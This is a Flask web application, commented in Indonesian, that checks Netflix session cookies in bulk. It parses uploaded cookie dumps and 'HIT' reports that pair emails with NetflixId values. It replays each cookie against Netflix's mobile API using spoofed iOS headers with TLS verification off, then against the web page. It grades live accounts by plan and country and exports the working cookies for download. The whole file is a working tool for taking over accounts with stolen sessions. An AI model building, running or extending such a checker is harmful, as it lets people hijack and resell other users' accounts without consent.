import io
import json
import os
import re
import urllib.parse
import zipfile
from concurrent.futures import ThreadPoolExecutor, as_completed

from flask import Flask, request, render_template, jsonify, send_file
import requests
from requests.exceptions import RequestException

app = Flask(__name__)

# --- Batas keamanan ---
MAX_ZIP_SIZE_BYTES = 10 * 1024 * 1024
MAX_FILE_SIZE_BYTES = 5 * 1024 * 1024
MAX_TOTAL_UNCOMPRESSED_BYTES = 50 * 1024 * 1024
MAX_FILES_IN_ZIP = 150
MAX_CONCURRENT_WORKERS = 3

# --- Konstanta API Netflix ---
NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}

NFTOKEN_BASE_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Jakarta",
}

WEB_CHECK_URL = "https://www.netflix.com/browse"
WEB_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.9",
}


def extract_plan_from_html(html: str) -> dict:
    """
    Mengekstrak info paket/plan, kualitas, dan jumlah stream dari HTML Netflix.
    """
    info = {
        "plan": "Tidak diketahui",
        "quality": "",
        "streams": None,
        "country": "",
    }
    if not html:
        return info

    # Normalisasi escaped quote agar regex mudah membaca JSON
    normalized = html.replace('\\"', '"')

    # 1. Cari nama paket (berbagai kemungkinan key di Netflix)
    plan_patterns = [
        r'"localizedPlanName"\s*:\s*"([^"]+)"',
        r'"planName"\s*:\s*"([^"]+)"',
        r'"memberPlan"\s*:\s*"([^"]+)"',
        r'"currentPlan"\s*:\s*"([^"]+)"',
        r'"plan"\s*:\s*\{[^}]*?"name"\s*:\s*"([^"]+)"',
        r'"subscriptionPlan"\s*:\s*"([^"]+)"',
        r'"planCode"\s*:\s*"([^"]+)"',
    ]
    for pat in plan_patterns:
        m = re.search(pat, normalized, re.IGNORECASE)
        if m and m.group(1):
            info["plan"] = m.group(1).strip()
            break

    # 2. Cari kualitas video (UHD / HD / SD)
    q_match = re.search(r'"videoQuality"\s*:\s*"([^"]+)"', normalized, re.IGNORECASE)
    if q_match:
        info["quality"] = q_match.group(1).strip().upper()
    else:
        # Fallback deteksi teks umum
        upper_html = normalized.upper()
        if "ULTRA HD" in upper_html or "4K" in upper_html:
            info["quality"] = "UHD"
        elif "HD" in upper_html and "SD" not in upper_html:
            info["quality"] = "HD"
        elif "SD" in upper_html:
            info["quality"] = "SD"

    # 3. Cari jumlah stream bersamaan (maxStreams / simultaneousStreams)
    s_match = re.search(r'"(?:maxStreams|simultaneousStreams|streams)"\s*:\s*(\d+)', normalized, re.IGNORECASE)
    if s_match:
        try:
            info["streams"] = int(s_match.group(1))
        except ValueError:
            pass

    # 4. Cari negara
    c_match = re.search(r'"countryOfSignup"\s*:\s*"([A-Z]{2})"', normalized)
    if c_match:
        info["country"] = c_match.group(1)

    # 5. Jika nama plan masih Tidak diketahui, inferensi dari Streams/Quality
    if info["plan"] == "Tidak diketahui":
        streams = info["streams"]
        quality = info["quality"]
        if streams == 4 or quality == "UHD":
            info["plan"] = "Premium (4K)"
        elif streams == 2 or quality == "HD":
            info["plan"] = "Standard (HD)"
        elif streams == 1 or quality == "SD":
            info["plan"] = "Basic (SD)"
        elif "ADS" in normalized.upper() or "WITH ADS" in normalized.upper():
            info["plan"] = "Standard with Ads"

    # Tambahkan detail kualitas & streams ke label jika ada
    if info["plan"] != "Tidak diketahui":
        extra = []
        if info["quality"]:
            extra.append(info["quality"])
        if info["streams"]:
            extra.append(f"{info['streams']} Streams")
        if extra and "(" not in info["plan"]:
            info["plan"] = f"{info['plan']} ({' • '.join(extra)})"

    return info


def parse_hit_report(content: str) -> list[tuple[str, str]]:
    """
    Mendeteksi dan mem-parsing file laporan multi-HIT
    yang berisi baris '• Cookie: NetflixId=...' dan '• Email: ...'.
    """
    hits = []
    lines = content.splitlines()
    current_email = ""
    current_hit_num = 0

    for line in lines:
        stripped = line.strip()
        if "HIT #" in stripped:
            m = re.search(r"HIT\s*#(\d+)", stripped)
            if m:
                current_hit_num = int(m.group(1))
                current_email = ""

        if "• Email:" in stripped or stripped.startswith("Email:"):
            m = re.search(r"Email:\s*([^\s]+)", stripped)
            if m:
                current_email = m.group(1)

        if "• Cookie:" in stripped or stripped.startswith("Cookie:"):
            m = re.search(r"Cookie:\s*(.+)", stripped)
            if m:
                cookie_str = m.group(1).strip()
                if "NetflixId=" in cookie_str:
                    idx = current_hit_num if current_hit_num else (len(hits) + 1)
                    name = f"HIT #{idx}"
                    if current_email:
                        name += f" - {current_email}"
                    hits.append((name, cookie_str))

    if hits:
        return hits

    matches = re.findall(r"(NetflixId=[^\s]+(?:;\s*SecureNetflixId=[^\s]+)?)", content)
    if matches:
        return [(f"HIT #{i + 1}", m) for i, m in enumerate(matches)]

    return []


def parse_cookie_content(content: str) -> dict:
    """Mem-parsing konten cookie (JSON array, Netscape, string mentah, atau regex)."""
    content = content.strip()
    cookies = {}

    def clean_text(text):
        if not isinstance(text, str):
            return text
        return text.encode("ascii", "ignore").decode("ascii")

    try:
        data = json.loads(content)
        if isinstance(data, list):
            for cookie in data:
                name = cookie.get("name")
                value = cookie.get("value")
                if name and value is not None:
                    cookies[clean_text(name)] = clean_text(value)
            if cookies:
                return cookies
    except json.JSONDecodeError:
        pass

    for line in content.splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
            continue
        parts = line.split("\t")
        if len(parts) >= 7:
            cookies[clean_text(parts[5])] = clean_text(parts[6])
    if cookies:
        return cookies

    for pair in content.split(";"):
        if "=" in pair:
            key, value = pair.split("=", 1)
            key_clean = clean_text(key.strip())
            val_clean = clean_text(value.strip())
            if key_clean and val_clean:
                cookies[key_clean] = val_clean

    if "NetflixId" not in cookies:
        nid_match = re.search(r"NetflixId=([^\s;]+)", content)
        if nid_match:
            cookies["NetflixId"] = clean_text(nid_match.group(1))
    if "SecureNetflixId" not in cookies:
        snid_match = re.search(r"SecureNetflixId=([^\s;]+)", content)
        if snid_match:
            cookies["SecureNetflixId"] = clean_text(snid_match.group(1))

    return cookies


def check_cookie_validity(cookies: dict) -> tuple[bool, str, dict]:
    """
    Verifikasi Ganda: API Mobile & Web (deteksi Hold Pay + ekstrak paket/plan).
    Mengembalikan (is_valid, reason, details_dict).
    """
    details = {"plan": "Tidak diketahui", "country": "-"}

    netflix_id = cookies.get("NetflixId")
    secure_netflix_id = cookies.get("SecureNetflixId")

    if not netflix_id:
        return False, "Cookie NetflixId tidak ditemukan", details

    def safe_str(s):
        if not isinstance(s, str):
            s = str(s)
        return s.encode("latin-1", "ignore").decode("latin-1")

    # LANGKAH 1: Verifikasi API Mobile
    session_mobile = requests.Session()
    safe_nid = safe_str(urllib.parse.unquote(netflix_id))
    session_mobile.cookies.set("NetflixId", safe_nid, domain=".netflix.com")

    if secure_netflix_id:
        safe_snid = safe_str(urllib.parse.unquote(secure_netflix_id))
        session_mobile.cookies.set("SecureNetflixId", safe_snid, domain=".netflix.com")

    session_mobile.headers.update(NFTOKEN_BASE_HEADERS)

    try:
        response = session_mobile.get(
            NFTOKEN_API_URL,
            params=NFTOKEN_QUERY_PARAMS,
            timeout=10,
            verify=False,
        )
        if response.status_code != 200:
            return False, "Gagal API (HTTP Error)", details
        data = response.json()
        token = (
            (data.get("value") or {})
            .get("account", {})
            .get("token", {})
            .get("default", {})
            .get("token")
        )
        if not token:
            return False, "Gagal generate token (Cookie mati)", details
    except (RequestException, json.JSONDecodeError, KeyError):
        return False, "Gagal API (Request Error)", details
    finally:
        session_mobile.close()

    # LANGKAH 2: Verifikasi Web & Deteksi Hold Pay + Ekstrak Plan
    session_web = requests.Session()
    for k, v in cookies.items():
        safe_v = safe_str(urllib.parse.unquote(v))
        session_web.cookies.set(k, safe_v, domain=".netflix.com")

    session_web.headers.update(WEB_HEADERS)

    try:
        web_resp = session_web.get(WEB_CHECK_URL, timeout=10, allow_redirects=True)
        html_text = web_resp.text or ""
        html_lower = html_text.lower()

        # Ekstrak info paket dari HTML sebelum mengecek Hold Pay
        parsed_plan = extract_plan_from_html(html_text)
        details["plan"] = parsed_plan.get("plan", "Tidak diketahui")
        details["country"] = parsed_plan.get("country") or "-"

        # Cek Hold Pay
        hold_keywords = [
            "update your payment information",
            "unable to process your last payment",
            "perbarui informasi pembayaran",
            "add a payment method",
            "your account is on hold",
            "akun anda ditangguhkan",
        ]
        for keyword in hold_keywords:
            if keyword in html_lower:
                return False, "Hold Pay (Tagihan belum dibayar)", details

        if "login" in web_resp.url.lower():
            if not secure_netflix_id:
                return True, "Valid (Mobile API)", details
            return False, "Cookie mati (Redirect ke Login)", details

        if "billing" in web_resp.url.lower() or "youraccount" in web_resp.url.lower():
            return False, "Hold Pay / Suspend", details

        if web_resp.status_code == 200:
            return True, "Valid", details

    except RequestException:
        return False, "Gagal cek Web", details
    finally:
        session_web.close()

    return False, "Tidak diketahui", details


def process_cookie_content(content: str, filename: str) -> dict:
    """Memproses satu konten cookie dan mengembalikan status validasi + plan."""
    try:
        cookies = parse_cookie_content(content)
        if not cookies:
            return {"filename": filename, "valid": False, "plan": "Tidak diketahui", "error": "Tidak ada cookie valid."}

        if "NetflixId" not in cookies:
            return {"filename": filename, "valid": False, "plan": "Tidak diketahui", "error": "Cookie NetflixId tidak ditemukan."}

        is_valid, reason, details = check_cookie_validity(cookies)

        if is_valid:
            cookie_string = ";".join(f"{k}={v}" for k, v in cookies.items())
            return {
                "filename": filename,
                "valid": True,
                "cookie_string": cookie_string,
                "status": reason,
                "plan": details.get("plan", "Tidak diketahui"),
                "country": details.get("country", "-"),
            }
        else:
            return {
                "filename": filename,
                "valid": False,
                "plan": details.get("plan", "Tidak diketahui"),
                "country": details.get("country", "-"),
                "error": reason,
            }

    except Exception as e:
        return {"filename": filename, "valid": False, "plan": "Tidak diketahui", "error": f"Error: {str(e)}"}


def extract_cookie_files_from_zip(zip_bytes: bytes) -> list[tuple[str, str]]:
    """Ekstrak file .txt/.json dari ZIP. Jika berisi laporan multi-HIT, otomatis dipecah."""
    try:
        zf = zipfile.ZipFile(io.BytesIO(zip_bytes))
    except zipfile.BadZipFile:
        raise ValueError("File ZIP tidak valid atau rusak.")

    with zf:
        candidates = []
        total_uncompressed = 0

        for info in zf.infolist():
            if info.is_dir():
                continue
            normalized = info.filename.replace("\\", "/")
            base = os.path.basename(normalized)
            if not base or base.startswith(".") or normalized.startswith("__MACOSX/"):
                continue
            if not base.lower().endswith((".txt", ".json")):
                continue
            if info.file_size > MAX_FILE_SIZE_BYTES:
                continue

            total_uncompressed += info.file_size
            if total_uncompressed > MAX_TOTAL_UNCOMPRESSED_BYTES:
                raise ValueError(f"Total ukuran file melebihi batas {MAX_TOTAL_UNCOMPRESSED_BYTES // (1024 * 1024)} MB.")
            candidates.append(info)

        if not candidates:
            raise ValueError("Tidak ada file .txt atau .json di dalam ZIP.")

        extracted = []
        for info in candidates:
            try:
                raw = zf.read(info.filename)
                text = raw.decode("utf-8", errors="ignore")

                if info.filename.lower().endswith(".txt") and ("• Cookie:" in text or "Cookie:" in text):
                    hits = parse_hit_report(text)
                    if len(hits) > 1:
                        extracted.extend(hits)
                        continue

                extracted.append((info.filename, text))
            except Exception:
                extracted.append((info.filename, ""))

        if len(extracted) > MAX_FILES_IN_ZIP:
            raise ValueError(f"Jumlah file/HIT ({len(extracted)}) melebihi batas maksimal {MAX_FILES_IN_ZIP}.")

        return extracted


def parse_cookies_json_array(content: str) -> list[tuple[str, str]]:
    """Mem-parsing file cookies.json (array of strings) menjadi list (filename, cookie_string)."""
    try:
        data = json.loads(content)
    except json.JSONDecodeError:
        raise ValueError("File JSON tidak valid.")

    if not isinstance(data, list):
        raise ValueError("Format cookies.json harus berupa array of strings.")

    extracted = []
    for idx, item in enumerate(data):
        if not isinstance(item, str):
            continue
        fname = f"cookie_{idx + 1}.txt"
        extracted.append((fname, item))

    if not extracted:
        raise ValueError("Tidak ada cookie string valid di dalam array JSON.")

    return extracted


# --------------------------- ROUTES ---------------------------

@app.route("/", methods=["GET", "POST"])
def index():
    if request.method == "POST":
        if "cookie_file" not in request.files:
            return jsonify({"error": "Tidak ada file yang diunggah."}), 400

        file = request.files["cookie_file"]
        if not file.filename:
            return jsonify({"error": "Nama file kosong."}), 400

        filename_lower = file.filename.lower()
        file_bytes = file.read()

        # ============ MODE ZIP ============
        if filename_lower.endswith(".zip"):
            if len(file_bytes) > MAX_ZIP_SIZE_BYTES:
                return jsonify({"error": f"File ZIP terlalu besar (maks {MAX_ZIP_SIZE_BYTES // (1024 * 1024)} MB)."}), 400
            try:
                tasks = extract_cookie_files_from_zip(file_bytes)
            except ValueError as e:
                return jsonify({"error": str(e)}), 400

        # ============ MODE JSON (Array of Strings) ============
        elif filename_lower.endswith(".json"):
            try:
                content = file_bytes.decode("utf-8", errors="ignore")
                tasks = parse_cookies_json_array(content)
            except ValueError as e:
                return jsonify({"error": str(e)}), 400

        # ============ MODE TXT (Single Cookie atau Laporan Multi-HIT) ============
        elif filename_lower.endswith(".txt"):
            try:
                content = file_bytes.decode("utf-8", errors="ignore")
                hits = parse_hit_report(content)
                if hits:
                    tasks = hits
                else:
                    tasks = [(file.filename, content)]
            except Exception as e:
                return jsonify({"error": f"Gagal membaca file TXT: {str(e)}"}), 400

        else:
            return jsonify({"error": "Format file tidak didukung. Gunakan .zip, .json, atau .txt"}), 400

        # --- Proses paralel ---
        results = []
        with ThreadPoolExecutor(max_workers=MAX_CONCURRENT_WORKERS) as executor:
            future_map = {
                executor.submit(process_cookie_content, content, fname): fname
                for fname, content in tasks
            }
            for future in as_completed(future_map):
                results.append(future.result())

        results.sort(key=lambda r: r["filename"])

        valid_cookie_strings = []
        for r in results:
            if r["valid"] and "cookie_string" in r:
                valid_cookie_strings.append(r["cookie_string"])

        tmp_path = "/tmp/valid_cookies.json"
        try:
            with open(tmp_path, "w", encoding="utf-8") as f:
                json.dump(valid_cookie_strings, f, indent=2, ensure_ascii=False)
            download_available = True
        except Exception as e:
            download_available = False
            print(f"Gagal menyimpan file sementara: {e}")

        success_count = len(valid_cookie_strings)
        return jsonify({
            "mode": "batch" if len(tasks) > 1 or filename_lower.endswith((".zip", ".json")) else "single",
            "total": len(results),
            "success": success_count,
            "failed": len(results) - success_count,
            "results": results,
            "download_available": download_available,
            "download_url": "/download-cookies" if download_available else None,
        })

    return render_template("index.html")


@app.route("/download-cookies")
def download_cookies():
    tmp_path = "/tmp/valid_cookies.json"
    if not os.path.exists(tmp_path):
        return jsonify({"error": "File tidak ditemukan. Silakan proses ulang."}), 404
    return send_file(tmp_path, as_attachment=True, download_name="cookies.json", mimetype="application/json")
